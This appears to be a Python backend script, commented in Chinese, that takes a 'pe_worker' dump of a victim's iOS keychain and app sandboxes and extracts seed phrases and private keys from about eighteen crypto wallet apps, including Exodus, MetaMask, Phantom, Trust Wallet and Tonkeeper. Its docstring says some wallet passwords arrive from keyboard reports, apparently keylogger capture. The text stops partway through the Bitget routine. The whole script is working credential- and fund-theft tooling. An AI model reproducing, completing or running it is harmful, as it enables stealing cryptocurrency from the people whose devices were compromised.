#!/usr/bin/env python3
"""
从 pe_worker payload.bin 导出数据中解密钱包（无暴力破解）。
不内置样例密码。Bitget、Solflare 的 PIN 从钥匙串推导。要 App 密码的 10 个钱包不在第一次解密里。

══════════════════════════════════════════════════════════════════════════════
可完整解密的钱包（6 个 App，7 条助记词）— 解密流程
══════════════════════════════════════════════════════════════════════════════

1. Exodus
   来源: keychain → accessGroup VK5Q293EVL.exodus-movement.exodus
   方法: keychain 条目 data 为 JSON，mnemonic 字段明文存储
   步骤: 读取 items → json.loads(data) → 取 mnemonic

2. Coin98
   来源: keychain → account = WALLET_SECURE_BACKUP
   方法: JSON 数组，每项含 mnemonic / privateKey / address 明文
   步骤: 读取 → json.loads → 去重 mnemonic

3. Uniswap
   来源: keychain → account 前缀 com.uniswap.mobile.mnemonic.* / privateKey.*
   方法: UTF-8 明文字符串（助记词或 zprv 扩展私钥）
   步骤: kc_utf8(item) 直接读取

4. Phantom
   来源: keychain → account 含 .vault.seed.
   方法: JSON 含 entropy 字典 {0:byte, 1:byte, ...} → BIP39
   步骤: entropy bytes → Mnemonic.to_mnemonic()

5. Trust Wallet（2 个 keystore）
   来源: sandbox/trust_wallet/UTC--* + keychain trustwalletUTC--* hash
   方法: 密码 = keychain 中 trustwalletUTC--{timestamp}--{uuid} 的值（64 字符 hex，非用户 PIN）
   步骤: PBKDF2/scrypt → Keccak256 MAC 校验 → AES-CTR 解密 → 助记词

6. Bitpie
   来源: keychain → account = seedPhraseEntropy（hex）
   方法: 16 字节 entropy → BIP39 助记词
   步骤: unhexlify → Mnemonic.to_mnemonic()

7. imToken
   来源: sandbox/imtoken → Documents/walletsV2/*.json
   方法: Ethereum keystore（scrypt/PBKDF2 + AES-CTR）
   步骤: 第一次解密不跑。密码由键盘上报后给定时任务。

8. TronLink
   来源: sandbox Documents/keystore/UTC--<时间>--<地址>
         （同目录 *tronlink*.json / *tronlink*.bin 会自动并入）
   方法: scrypt + AES-128-CTR；明文是助记词，末尾带 NUL
   步骤: 第一次解密不跑。密码由键盘上报后给定时任务。

要密码的 10 个钱包由定时任务解密。
"""
import json
import base64
import binascii
import hashlib
import plistlib
import re
from datetime import datetime

from Crypto.Cipher import AES
from Crypto.Protocol.KDF import scrypt as crypto_scrypt, PBKDF2
from Crypto.Hash import keccak, SHA256, SHA512
from nacl.secret import SecretBox
from nacl.bindings import crypto_secretbox_open

DEFAULT_INPUT = ""
DEFAULT_OUTPUT = ""

# 不内置任何样例密码。要密码的 10 个钱包由定时任务传入。
METAMASK_KNOWN_PASSWORDS = ()
IMTOKEN_KNOWN_PASSWORDS = ()
TRONLINK_KNOWN_PASSWORDS = ()
GLOBAL_WALLET_KNOWN_PASSWORDS = ()  # TokenPocket
OKX_KNOWN_PASSWORDS = ()
COINBASE_KNOWN_PASSWORDS = ()
RONIN_KNOWN_PASSWORDS = ()
TONKEEPER_KNOWN_PASSWORDS = ()
TONHUB_KNOWN_PASSWORDS = ()
MYTONWALLET_KNOWN_PASSWORDS = ()

# Bitget 算法常量，不是用户密码。PIN 从钥匙串 kPinPasswordNew 推导。
BITGET_POOL516_SALT = "b13761"
BITGET_PEPPER = "%^&*(qlwemrqiwe)"

# pe_worker pre-classifies 12 apps under keychain.wallets; full keychain has more.
WALLET_ACCESS_GROUPS = {
    "bitpie": ["2BFB48Q7AB.com.bitpie.wallet"],
    "trustwallet": ["9873B38DWV.com.sixdays.trust", "group.com.sixdays.trust"],
    "imtoken": ["33TTGQRSP8.im.token.app", "group.im.token.app"],
    "phantom": ["74UR4AUZ34.app.phantom", "group.app.phantom.appsflyer.keychain"],
    "uniswap": ["JH3UHGZD75.com.uniswap.mobile"],
    "bitget": ["KKTVFHS52S.com.bitkeep.os", "group.com.bitkeep.os.appsflyer.keychain"],
    "metamask": ["48XVW22RCG.io.metamask.MetaMask"],
    "tronlink": ["2GRA8Q4F9H.com.tronlink.hdwallet", "group.com.tronlink.walletconnect"],
    "coin98": ["4JLUM47S98.coin98.crypto.finance.insights"],
    "solflare": ["983455LDJ5.com.solflare.mobile", "group.com.solflare.mobile.appsflyer.keychain"],
    "exodus": ["VK5Q293EVL.exodus-movement.exodus", "VK5Q293EVL.exodusmovement.exodus"],
    "tonkeeper": ["CT523DK2KC.com.jbig.tonkeeper.shared"],
    "tonhub": ["4CFQ3FG324.com.tonhub.app", "group.com.tonhub.app.appsflyer.keychain"],
    "okx": [
        "AV45L23823.com.okex.OKExAppstoreFull",
        "CSTMA2CT39.com.okex.OKExAppstoreFullBFTX",
        "group.com.okx.wallet.walletconnect",
        "group.com.OKEx.walletconnectFull",
    ],
    "coinbase_wallet": ["BH32JXCQWU.com.bakkenbaeck.token"],
    "mytonwallet": ["Y54Z4K69Z9.org.mytonwallet.app"],
    "ronin_wallet": ["768T27S278.com.skymavis.Genesis"],
    "global_wallet": ["PBVM2VS547.com.global.wallet.ios", "group.com.global.wallet.ios"],
    "krystal": [],
}

# Substring needles (agrp/service/account), aligned with pe_main p7_walletRules.
WALLET_AGR_NEEDLES = {
    "bitpie": ["bitpie"],
    "trustwallet": ["sixdays.trust", "group.com.sixdays"],
    "imtoken": ["im.token", "imtoken", "token.im", "group.im.token"],
    "phantom": ["app.phantom"],
    "uniswap": ["uniswap"],
    "bitget": ["bitkeep", "bg@@"],
    "metamask": ["io.metamask", "metamask"],
    "tronlink": ["tronlink"],
    "coin98": ["coin98"],
    "solflare": ["solflare"],
    "exodus": ["exodus"],
    "tonkeeper": ["tonkeeper", "jbig.tonkeeper"],
    "tonhub": ["tonhub"],
    "okx": ["okinc.okex", "okex", "com.okx", "okx.wallet"],
    "coinbase_wallet": ["org.toshi", "bakkenbaeck.token"],
    "mytonwallet": ["mytonwallet", "org.mytonwallet"],
    "ronin_wallet": ["skymavis"],
    "global_wallet": ["tokenpocket", "global.wallet", "pro.tokenpocket"],
    "krystal": ["kyrd.krystal", "krystal"],
}

# pe_worker p7 dumps under these keychain.wallets keys.
WALLET_DUMP_KEYS = {
    "bitpie": ["bitpie"],
    "trustwallet": ["trustwallet"],
    "imtoken": ["imtoken"],
    "phantom": ["phantom"],
    "uniswap": ["uniswap"],
    "bitget": ["bitget"],
    "metamask": ["metamask"],
    "tronlink": ["tronlink"],
    "coin98": ["coin98"],
    "solflare": ["solflare"],
    "exodus": ["exodus"],
    "tonkeeper": ["tonkeeper"],
    "tonhub": ["tonhub"],
    "okx": ["okx"],
    "coinbase_wallet": ["coinbase", "coinbase_wallet"],
    "mytonwallet": ["mytonwallet"],
    "ronin_wallet": ["ronin", "ronin_wallet"],
    "global_wallet": ["tokenpocket", "global_wallet"],
    "krystal": ["krystal"],
}

NOT_IN_EXPORT = [
    "tokenpocket (pro.tokenpocket / TokenPocket)",
    "Trust Wallet duplicate sandbox key: trust_wallet",
]

def kc_raw(item):
    dh = item.get("dataHex")
    return binascii.unhexlify(dh) if dh else b""


def kc_utf8(item):
    raw = kc_raw(item)
    if not raw:
        return None
    try:
        return raw.decode("utf-8")
    except Exception:
        return None


def kc_json(item):
    s = kc_utf8(item)
    if s and s[:1] in "{[":
        try:
            return json.loads(s)
        except Exception:
            pass
    return None


def iter_keychain_items(data):
    for tname in ("genp", "inet", "keys", "cert"):
        for item in data["keychain"]["tables"].get(tname, {}).get("items", []):
            item = dict(item)
            item["_table"] = tname
            yield item


def items_for_wallet(data, wallet_name):
    groups = set(WALLET_ACCESS_GROUPS.get(wallet_name, []))
    needles = [n.lower() for n in WALLET_AGR_NEEDLES.get(wallet_name, []) if n]
    out = []
    seen = set()

    def add(item):
        key = (
            str(item.get("accessGroup") or ""),
            str(item.get("account") or ""),
            str(item.get("service") or ""),
            str(item.get("dataHex") or ""),
        )
        if key in seen:
            return
        seen.add(key)
        out.append(item)

    for item in iter_keychain_items(data):
        ag = item.get("accessGroup") or ""
        if ag in groups:
            add(item)
            continue
        hay = " ".join([ag, str(item.get("service") or ""), str(item.get("account") or "")]).lower()
        if any(n in hay for n in needles):
            add(item)

    wallets = (data.get("keychain") or {}).get("wallets") or {}
    for dump_key in WALLET_DUMP_KEYS.get(wallet_name, [wallet_name]):
        for item in (wallets.get(dump_key) or {}).get("items") or []:
            if isinstance(item, dict):
                add(item)
    return out


def discover_wallets(data):
    found = {w for w, groups in WALLET_ACCESS_GROUPS.items() if items_for_wallet(data, w)}
    if data.get("sandbox", {}).get("trust_wallet") and "trustwallet" not in found:
        found.add("trustwallet")
    if _tronlink_sandbox_maps(data):
        found.add("tronlink")
    return sorted(found)


def cryptojs_aes_decrypt(cipher_b64, password, salt_b64, iv_hex):
    salt = base64.b64decode(salt_b64)
    iv = binascii.unhexlify(iv_hex)
    ct = base64.b64decode(cipher_b64)
    pwd = password.encode("utf-8") if isinstance(password, str) else password
    derived = b""
    prev = b""
    while len(derived) < 48:
        prev = hashlib.md5(prev + pwd + salt).digest()
        derived += prev
    key = derived[:32]
    for use_iv in (iv, derived[32:48]):
        try:
            pt = AES.new(key, AES.MODE_CBC, use_iv).decrypt(ct)
            pad = pt[-1]
            if 1 <= pad <= 16 and pt[-pad:] == bytes([pad] * pad):
                text = pt[:-pad].decode("utf-8", errors="replace")
                if text:
                    return text
        except Exception:
            pass
    return None


def derive_passwords(data):
    """Collect passwords derivable from export fields (not brute force)."""
    derived = []

    def add(source, wallet, value):
        if not value:
            return
        for entry in derived:
            if entry["password"] == value:
                entry["sources"].append({"wallet": wallet, "source": source})
                return
        derived.append({
            "password": value,
            "sources": [{"wallet": wallet, "source": source}],
        })

    for item in data["keychain"]["wallets"].get("trustwallet", {}).get("items", []):
        if item.get("account") == "trust.account":
            add("keychain.trust.account", "trustwallet", kc_utf8(item))

    for item in data["keychain"]["wallets"].get("solflare", {}).get("items", []):
        if item.get("account") == "passcode_vault":
            raw = kc_utf8(item)
            if raw:
                try:
                    add("keychain.passcode_vault (base64 decode)", "solflare", base64.b64decode(raw).decode())
                except Exception:
                    pass

    bitget_pin = _bitget_stored_pin(data)
    if bitget_pin:
        add("keychain.kPinPasswordNew via aesKeyName", "bitget", bitget_pin)

    # Trust keystore passwords are UTC hash strings in keychain (not user PIN).
    for item in data["keychain"]["wallets"].get("trustwallet", {}).get("items", []):
        acc = item.get("account", "")
        if acc.startswith("trustwalletUTC--") and "Migration" not in acc and "hd-wallet" not in acc:
            h = kc_utf8(item)
            if h:
                add(f"keychain.{acc}", "trustwallet", h)

    return derived


def merge_extra_passwords(derived_passwords, extras, wallet_label="extra"):
    """Return a copy of derived_passwords with additional passwords to try."""
    merged = [{"password": d["password"], "sources": list(d["sources"])} for d in derived_passwords]
    for pwd in extras:
        if not pwd:
            continue
        for entry in merged:
            if entry["password"] == pwd:
                entry["sources"].append({"wallet": wallet_label, "source": "known_or_cli_password"})
                break
        else:
            merged.append(
                {
                    "password": pwd,
                    "sources": [{"wallet": wallet_label, "source": "known_or_cli_password"}],
                }
            )
    return merged


def decrypt_eth_keystore(crypto, password):
    kp = crypto["kdfparams"]
    salt = binascii.unhexlify(kp["salt"])
    ciphertext = binascii.unhexlify(crypto["ciphertext"])
    iv = binascii.unhexlify(crypto["cipherparams"]["iv"])
    mac_expected = binascii.unhexlify(crypto["mac"])
    dklen = kp["dklen"]
    pwd = password.encode("utf-8") if isinstance(password, str) else password
    if crypto["kdf"] == "scrypt":
        derived = crypto_scrypt(pwd, salt, dklen, N=kp["n"], r=kp["r"], p=kp["p"])
    else:
        derived = PBKDF2(pwd, salt, dklen, count=kp["c"], hmac_hash_module=SHA256)
    enc_key, mac_key = derived[:16], derived[16:32]
    k = keccak.new(digest_bits=256)
    k.update(mac_key + ciphertext)
    if k.digest() != mac_expected:
        return None
    return AES.new(enc_key, AES.MODE_CTR, initial_value=iv, nonce=b"").decrypt(ciphertext)


def decrypt_metamask_vault(vault, password):
    salt = base64.b64decode(vault["salt"])
    iv = binascii.unhexlify(vault["iv"])
    raw = base64.b64decode(vault["cipher"])
    iterations = vault["keyMetadata"]["params"]["iterations"]
    key = PBKDF2(password.encode(), salt, 32, count=iterations, hmac_hash_module=SHA256)
    ciphertext, tag = raw[:-16], raw[-16:]
    return AES.new(key, AES.MODE_GCM, nonce=iv).decrypt_and_verify(ciphertext, tag)


def try_solflare_vault_decrypt(enc, meta, password):
    """Try Solflare mobile vault formats with a derived passcode."""
    attempts = []
    pwd = password.encode("utf-8")

    try:
        import base58
        pwd_variants = [
            ("plain", pwd),
            ("sha512_base58", base58.b58encode(hashlib.sha512(pwd).digest())),
        ]
    except ImportError:
        pwd_variants = [("plain", pwd)]

    blob_pairs = [("default_encrypted", enc), ("entities_metadata", meta)]
    for pv_name, pv in pwd_variants:
        for blob_name, blob in blob_pairs:
            for iters in (600000, 100000, 10000):
                for salt_len in (16, 32):
                    if len(blob) < salt_len + 24 + 16:
                        continue
                    salt = blob[:salt_len]
                    nonce = blob[salt_len : salt_len + 24]
                    ct = blob[salt_len + 24 :]
                    key = PBKDF2(pv, salt, 32, count=iters, hmac_hash_module=SHA256)
                    try:
                        pt = crypto_secretbox_open(ct, nonce, key)
                        if pt[:1] in (b"{", b"["):
                            return {
                                "status": "success",
                                "method": "passcode_vault_derived_pbkdf2_secretbox",
                                "variant": pv_name,
                                "blob": blob_name,
                                "iterations": iters,
                                "plaintext_preview": pt[:500].decode("utf-8", errors="replace"),
                            }
                    except Exception:
                        pass
                    attempts.append(f"{blob_name}/{pv_name}/pbkdf2-{iters}")

    # Cross-blob: parameters in meta, ciphertext in enc
    for pv_name, pv in pwd_variants:
        for iters in (600000, 100000, 10000):
            for salt_len in (16, 32):
                if len(meta) < salt_len + 24:
                    continue
                salt = meta[:salt_len]
                nonce = meta[salt_len : salt_len + 24]
                key = PBKDF2(pv, salt, 32, count=iters, hmac_hash_module=SHA256)
                for ct_name, ct in (("default_encrypted", enc), ("default_encrypted_tail", enc[24:])):
                    try:
                        n = enc[:24] if ct_name.endswith("tail") else nonce
                        c = ct
                        if len(n) != 24 or len(c) < 16:
                            continue
                        pt = crypto_secretbox_open(c, n, key)
                        if pt[:1] in (b"{", b"["):
                            return {
                                "status": "success",
                                "method": "passcode_vault_derived_cross_blob",
                                "variant": pv_name,
                                "iterations": iters,
                                "plaintext_preview": pt[:500].decode("utf-8", errors="replace"),
                            }
                    except Exception:
                        pass

    return {
        "status": "failed",
        "method": "passcode_vault_derived",
        "reason": "default_encrypted/entities_metadata not decrypted with export-derived passcode (PBKDF2+secretbox variants tried)",
        "attempted_schemes": len(attempts),
    }


def extract_plaintext_keychain(data, results):
    exodus = []
    for item in data["keychain"]["wallets"].get("exodus", {}).get("items", []):
        j = kc_json(item)
        if j and "mnemonic" in j:
            exodus.append({"source": item.get("account"), "mnemonic": j["mnemonic"], "extra": j})
    if exodus:
        results["exodus"] = {"method": "keychain_plaintext", "wallets": exodus}

    for item in data["keychain"]["wallets"].get("coin98", {}).get("items", []):
        if item.get("account") == "WALLET_SECURE_BACKUP":
            j = kc_json(item)
            if j:
                uniq = {}
                for w in j:
                    m = w.get("mnemonic")
                    if m and m not in uniq:
                        uniq[m] = {
                            "mnemonic": m,
                            "privateKey": w.get("privateKey"),
                            "address": w.get("address"),
                            "chain": w.get("chain"),
                            "name": w.get("name"),
                        }
                results["coin98"] = {
                    "method": "keychain_plaintext",
                    "wallet_count": len(j),
                    "unique_mnemonics": list(uniq.values()),
                }

    uni = {"mnemonics": [], "private_keys": []}
    for item in data["keychain"]["wallets"].get("uniswap", {}).get("items", []):
        acc = item.get("account", "")
        s = kc_utf8(item)
        if not s:
            continue
        if acc.startswith("com.uniswap.mobile.mnemonic."):
            uni["mnemonics"].append({"account": acc, "mnemonic": s, "address": acc.split(".")[-1]})
        elif acc.startswith("com.uniswap.mobile.privateKey."):
            uni["private_keys"].append({"account": acc, "zprv": s, "address": acc.split(".")[-1]})
    if uni["mnemonics"] or uni["private_keys"]:
        results["uniswap"] = {"method": "keychain_plaintext", **uni}


def extract_phantom_entropy(data, results):
    try:
        from mnemonic import Mnemonic
    except ImportError:
        results["phantom"] = {"status": "failed", "reason": "mnemonic package missing"}
        return
    m = Mnemonic("english")
    found = []
    for item in data["keychain"]["wallets"].get("phantom", {}).get("items", []):
        acc_hex = item.get("account", "")
        try:
            acc = binascii.unhexlify(acc_hex).decode() if re.fullmatch(r"[0-9a-fA-F]+", acc_hex or "") else acc_hex
        except Exception:
            acc = acc_hex
        if ".vault.seed." not in acc and not acc.endswith(".seed"):
            continue
        j = kc_json(item)
        if not j or "entropy" not in j:
            continue
        ent = j["entropy"]
        if isinstance(ent, dict):
            entropy = bytes(int(ent[str(i)]) for i in range(len(ent)))
        else:
            continue
        found.append({"vault_id": j.get("identifier"), "name": j.get("name"), "mnemonic": m.to_mnemonic(entropy)})
    if found:
        results["phantom"] = {"method": "entropy_to_bip39", "wallets": found}


def decrypt_trust_utc_hash(data, results):
    utc_hashes = {}
    for item in data["keychain"]["wallets"].get("trustwallet", {}).get("items", []):
        acc = item.get("account", "")
        if acc.startswith("trustwalletUTC--") and "Migration" not in acc and "hd-wallet" not in acc:
            key = acc.split("trustwalletUTC--")[1].split("-keystore")[0]
            utc_hashes[key] = kc_utf8(item)

    entries = []
    for fname, b64 in data.get("sandbox", {}).get("trust_wallet", {}).items():
        ks = json.loads(base64.b64decode(b64))
        ts_key = fname.split("UTC--", 1)[1] if "UTC--" in fname else ""
        pwd = utc_hashes.get(ts_key)
        entry = {"file": fname, "method": "keychain_utc_hash", "password_source": f"trustwalletUTC--{ts_key}"}
        if not pwd:
            entry["status"] = "failed"
            entry["reason"] = "no matching UTC hash in keychain"
        else:
            pt = decrypt_eth_keystore(ks["crypto"], pwd)
            if not pt:
                entry["status"] = "failed"
                entry["reason"] = "MAC mismatch with UTC hash"
            else:
                entry["status"] = "success"
                entry["mnemonic"] = pt.decode("utf-8", errors="replace")
                entry["keystore_id"] = ks.get("id")
        entries.append(entry)
    if entries:
        results["trustwallet"] = entries


def process_bitpie(data, results):
    entropy_hex = None
    hdseed = None
    for item in data["keychain"]["wallets"].get("bitpie", {}).get("items", []):
        acc = item.get("account")
        s = kc_utf8(item)
        if acc == "seedPhraseEntropy":
            entropy_hex = s
        elif acc == "userHDseed":
            hdseed = s
    out = {"keychain_items": len(data["keychain"]["wallets"].get("bitpie", {}).get("items", []))}
    if entropy_hex:
        try:
            from mnemonic import Mnemonic
            ent = binascii.unhexlify(entropy_hex)
            phrase = Mnemonic("english").to_mnemonic(ent)
            out.update({
                "status": "success",
                "method": "keychain_seedPhraseEntropy_to_bip39",
                "entropy_hex": entropy_hex,
                "mnemonic": phrase,
            })
        except Exception as e:
            out.update({"status": "failed", "reason": str(e)})
    else:
        out.update({"status": "partial", "reason": "no seedPhraseEntropy in keychain"})
    if hdseed:
        out["userHDseed_hex"] = hdseed
    results["bitpie"] = out


def _solflare_open_blob(blob, password):
    from Crypto.Util.Padding import unpad

    key = password.ljust(32).encode("utf-8")
    if len(key) != 32:
        return None
    pt = AES.new(key, AES.MODE_CTR, nonce=b"", initial_value=0).decrypt(blob)
    try:
        pt = unpad(pt, 16)
    except Exception:
        return None
    try:
        return json.loads(pt.decode("utf-8"))
    except Exception:
        return None


def _solflare_collect(obj, phrases, private_keys):
    if isinstance(obj, dict):
        mnemonic = obj.get("mnemonic")
        if isinstance(mnemonic, list):
            phrase = " ".join(str(w) for w in mnemonic)
            if _looks_like_mnemonic(phrase) and phrase not in phrases:
                phrases.append(phrase)
        elif isinstance(mnemonic, str) and _looks_like_mnemonic(mnemonic) and mnemonic not in phrases:
            phrases.append(mnemonic)
        secret = obj.get("key")
        address = obj.get("address")
        if isinstance(secret, str) and secret and secret != address and secret not in private_keys:
            private_keys.append(secret)
        for value in obj.values():
            _solflare_collect(value, phrases, private_keys)
    elif isinstance(obj, list):
        for value in obj:
            _solflare_collect(value, phrases, private_keys)


def process_solflare(data, results, derived_passwords, extra_passwords=None):
    items = {item.get("account"): kc_raw(item) for item in items_for_wallet(data, "solflare")}
    passwords = [""]
    for pwd in list(extra_passwords or []) + [d["password"] for d in derived_passwords]:
        if pwd not in passwords:
            passwords.append(pwd)
    blobs = []
    for account in ("default_encrypted", "entities_metadata"):
        raw = items.get(account)
        if not raw:
            continue
        try:
            blobs.append(base64.b64decode(raw))
        except Exception:
            continue
    phrases, private_keys = [], []
    for pwd in passwords:
        opened = False
        for blob in blobs:
            obj = _solflare_open_blob(blob, pwd)
            if obj is None:
                continue
            opened = True
            _solflare_collect(obj, phrases, private_keys)
        if opened and phrases:
            break
    if phrases or private_keys:
        out = {"status": "success", "method": "aes_sic_pkcs7_padded_pin"}
        if phrases:
            out["mnemonics"] = [{"mnemonic": p} for p in phrases]
        if private_keys:
            out["privateKeys"] = [{"privateKey": k} for k in private_keys]
        results["solflare"] = out
        return
    results["solflare"] = {
        "status": "partial",
        "method": "aes_sic_pkcs7_padded_pin",
        "reason": "vault present; password did not open it",
    }


def try_derived_passwords_on_vault(data, wallet, decrypt_fn, results, derived_passwords):
    # Same-device PIN may appear in multiple export fields (e.g. trust.account + passcode_vault).
    passwords = list(dict.fromkeys(d["password"] for d in derived_passwords))
    if not passwords:
        results[wallet] = {"status": "failed", "method": "derive_only", "reason": "no password derivable from export"}
        return

    for pwd in passwords:
        try:
            pt = decrypt_fn(pwd)
            if pt:
                src = next(
                    s["source"] for d in derived_passwords for s in d["sources"] if d["password"] == pwd
                )
                results[wallet] = {
                    "status": "success",
                    "method": "export_derived_password",
                    "password_source": src,
                    "password": pwd,
                    "plaintext": pt if isinstance(pt, (dict, list)) else pt,
                }
                return
        except Exception:
            pass

    results[wallet] = {
        "status": "failed",
        "method": "export_derived_password",
        "reason": "no export-derived password unlocked vault",
        "tried_sources": [s["source"] for d in derived_passwords for s in d["sources"]],
        "tried_passwords_count": len(passwords),
    }


def _imtoken_wallet_files(sandbox_imtoken):
    out = []
    for path, b64 in sandbox_imtoken.items():
        if "walletsV2" not in path or not path.endswith(".json"):
            continue
        try:
            wallet = json.loads(base64.b64decode(b64))
        except (json.JSONDecodeError, TypeError):
            continue
        if isinstance(wallet, dict) and wallet.get("crypto"):
            out.append((path, wallet))
    return out


def process_imtoken(data, results, derived_passwords, extra_passwords=None):
    im = data.get("sandbox", {}).get("imtoken", {})
    if not im:
        results["imtoken"] = {"status": "skipped", "reason": "no sandbox data"}
        return

    wallets = _imtoken_wallet_files(im)
    if not wallets:
        results["imtoken"] = {"status": "skipped", "reason": "no walletsV2 keystore JSON in sandbox"}
        return

    extras = list(IMTOKEN_KNOWN_PASSWORDS)
    if extra_passwords:
        extras.extend(extra_passwords)
    passwords_to_try = merge_extra_passwords(derived_passwords, extras, "imtoken")

    for fname, wallet in wallets:
        def decrypt_fn(pwd, w=wallet, f=fname):
            pt = decrypt_eth_keystore(w["crypto"], pwd)
            if pt:
                return {
                    "mnemonic": pt.decode("utf-8"),
                    "meta": w.get("imTokenMeta"),
                    "file": f,
                    "keystore_id": w.get("id"),
                }
            return None

        try_derived_passwords_on_vault(data, "imtoken", decrypt_fn, results, passwords_to_try)
        if results.get("imtoken", {}).get("status") == "success":
            return


def _metamask_phrase_from_mnemonic_field(mnemonic):
    if isinstance(mnemonic, list) and mnemonic and all(isinstance(x, int) for x in mnemonic):
        return bytes(mnemonic).decode("utf-8")
    if isinstance(mnemonic, str):
        return mnemonic
    return None


def _metamask_phrases_from_keyrings(keyrings):
    phrases = []
    if not isinstance(keyrings, list):
        return phrases
    for ring in keyrings:
        data = ring.get("data") if isinstance(ring, dict) else None
        if isinstance(data, dict) and "mnemonic" in data:
            phrase = _metamask_phrase_from_mnemonic_field(data["mnemonic"])
            if phrase:
                phrases.append(phrase)
    return phrases


def _decrypt_metamask_mobile_vault(vault, password):
    """MetaMask iOS quick-crypto vault: PBKDF2-SHA512(password, salt-string, 5000) + AES-256-CBC."""
    from Crypto.Util.Padding import unpad

    salt = vault["salt"].encode("utf-8")
    iv = binascii.unhexlify(vault["iv"])
    ct = base64.b64decode(vault["cipher"])
    iterations = (vault.get("keyMetadata") or {}).get("params", {}).get("iterations") or 5000
    key = PBKDF2(password.encode("utf-8"), salt, 32, count=iterations, hmac_hash_module=SHA512)
    pt = unpad(AES.new(key, AES.MODE_CBC, iv).decrypt(ct), 16)
    return json.loads(pt)


def _load_metamask_vault_from_tar(path):
    import tarfile

    member = "io.metamask.MetaMask/Documents/persistStore/persist-KeyringController"
    with tarfile.open(path, "r") as tf:
        try:
            raw = tf.extractfile(member).read()
        except Exception:
            return None
    obj = json.loads(raw)
    vault = obj.get("vault")
    if isinstance(vault, str):
        vault = json.loads(vault)
    return vault if isinstance(vault, dict) and vault.get("cipher") else None


def _find_metamask_sandbox_tar(input_hint=None):
    import os

    folders = []
    if input_hint:
        folders.append(os.path.dirname(os.path.abspath(input_hint)))
    folders.append(os.path.dirname(os.path.abspath(__file__)))
    seen = set()
    for folder in folders:
        if not folder or folder in seen:
            continue
        seen.add(folder)
        try:
            names = sorted(os.listdir(folder))
        except OSError:
            continue
        for name in names:
            lower = name.lower()
            if lower.startswith("sb_metamask") and lower.endswith(".bin"):
                return os.path.join(folder, name)
    return None


def process_metamask(data, results, derived_passwords, extra_passwords=None):
    vault = None
    source = None
    for item in data["keychain"]["wallets"].get("metamask", {}).get("items", []):
        if item.get("account") == "VAULT_BACKUP":
            vault = json.loads(kc_raw(item))
            source = "keychain_VAULT_BACKUP"
            break
    if not vault:
        for raw in _sandbox_file_bytes(data, "metamask").values():
            try:
                obj = json.loads(raw)
            except Exception:
                continue
            candidate = obj.get("vault") if isinstance(obj, dict) else None
            if isinstance(candidate, str):
                candidate = json.loads(candidate)
            if isinstance(candidate, dict) and candidate.get("cipher"):
                vault = candidate
                source = "sandbox.metamask"
                break
    if not vault:
        tar_path = _find_metamask_sandbox_tar()
        if tar_path:
            vault = _load_metamask_vault_from_tar(tar_path)
            if vault:
                source = tar_path

    if not vault:
        results["metamask"] = {"status": "skipped", "reason": "no VAULT_BACKUP and no sb_metamask.bin vault"}
        return

    passwords = [""]
    for pwd in list(METAMASK_KNOWN_PASSWORDS) + list(extra_passwords or []):
        if pwd not in passwords:
            passwords.append(pwd)
    for item in derived_passwords:
        pwd = item["password"]
        if pwd not in passwords:
            passwords.append(pwd)

    last_error = None
    for pwd in passwords:
        keyrings = None
        method = None
        try:
            if vault.get("cipher") and vault.get("salt") and vault.get("iv"):
                keyrings = _decrypt_metamask_mobile_vault(vault, pwd)
                method = "pbkdf2_sha512_aes256_cbc"
        except Exception as e:
            last_error = str(e)
        if keyrings is None and vault.get("cipher") and vault.get("keyMetadata"):
            try:
                keyrings = json.loads(decrypt_metamask_vault(vault, pwd))
                method = "pbkdf2_sha256_aes_gcm"
            except Exception as e:
                last_error = str(e)
        phrases = _metamask_phrases_from_keyrings(keyrings)
        if phrases:
            results["metamask"] = {
                "status": "success",
                "method": method,
                "source": source,
                "password": pwd,
                "mnemonics": [{"mnemonic": p} for p in phrases],
            }
            return

    results["metamask"] = {
        "status": "failed",
        "method": "metamask_vault",
        "source": source,
        "reason": last_error or "vault present but no mnemonic",
        "tried_passwords": passwords,
    }


def _tonkeeper_open_chunk(chunk, password):
    salt = binascii.unhexlify(chunk["salt"])
    ct = binascii.unhexlify(chunk["ct"])
    key = crypto_scrypt(
        password.encode("utf-8"),
        salt,
        32,
        N=chunk["N"],
        r=chunk["r"],
        p=chunk["p"],
    )
    # Tonkeeper stores the secretbox nonce in the first 24 bytes of salt, not in ct.
    layouts = ((salt[:24], ct), (ct[:24], ct[24:]))
    for nonce, box in layouts:
        try:
            return SecretBox(key).decrypt(box, nonce)
        except Exception:
            continue
    return None


def _phrase_text(value):
    if isinstance(value, (list, tuple)):
        return " ".join(str(w).strip() for w in value if str(w).strip())
    return str(value or "").strip()


def _tonkeeper_phrases(plaintext):
    text = plaintext.decode("utf-8", errors="replace")
    phrases = []
    try:
        obj = json.loads(text)
    except json.JSONDecodeError:
        obj = None
    if isinstance(obj, dict):
        for item in obj.values():
            if isinstance(item, dict) and item.get("mnemonic"):
                phrase = _phrase_text(item["mnemonic"])
                if _looks_like_mnemonic(phrase):
                    phrases.append(phrase)
            elif isinstance(item, str) and _looks_like_mnemonic(item):
                phrases.append(item.strip())
    if not phrases and _looks_like_mnemonic(text):
        phrases.append(" ".join(text.split()))
    return phrases


def process_tonkeeper(data, results, derived_passwords, extra_passwords=None):
    chunk = None
    for item in data["keychain"]["wallets"].get("tonkeeper", {}).get("items", []):
        if item.get("account") == "encrypted_chunk0":
            chunk = kc_json(item)
            break
    if not chunk:
        results["tonkeeper"] = {"status": "skipped", "reason": "no encrypted_chunk0"}
        return

    passwords = []
    for pwd in list(TONKEEPER_KNOWN_PASSWORDS) + list(extra_passwords or []):
        if pwd not in passwords:
            passwords.append(pwd)
    for item in derived_passwords:
        pwd = item["password"]
        if pwd not in passwords:
            passwords.append(pwd)

    for pwd in passwords:
        pt = _tonkeeper_open_chunk(chunk, pwd)
        if not pt:
            continue
        phrases = _tonkeeper_phrases(pt)
        if phrases:
            results["tonkeeper"] = {
                "status": "success",
                "method": "scrypt_secretbox_nonce_in_salt",
                "password": pwd,
                "mnemonics": [{"mnemonic": p} for p in phrases],
            }
            return

    results["tonkeeper"] = {
        "status": "failed",
        "method": "scrypt_secretbox_nonce_in_salt",
        "reason": "encrypted_chunk0 present; password did not open it",
    }


def _bitget_sha128_key(*parts):
    h = hashlib.sha256()
    for p in parts:
        if isinstance(p, str):
            h.update(p.encode())
        else:
            h.update(p)
    return h.digest()[:16]


def _bitget_gcm_plaintext(key, blob):
    if not blob or len(blob) <= 12:
        return None
    layouts = []
    # decryptWithAesGcm: length > 12, nonce = last 12 bytes (see App @ ~0x2b0054)
    tail_n, tail_body = blob[-12:], blob[:-12]
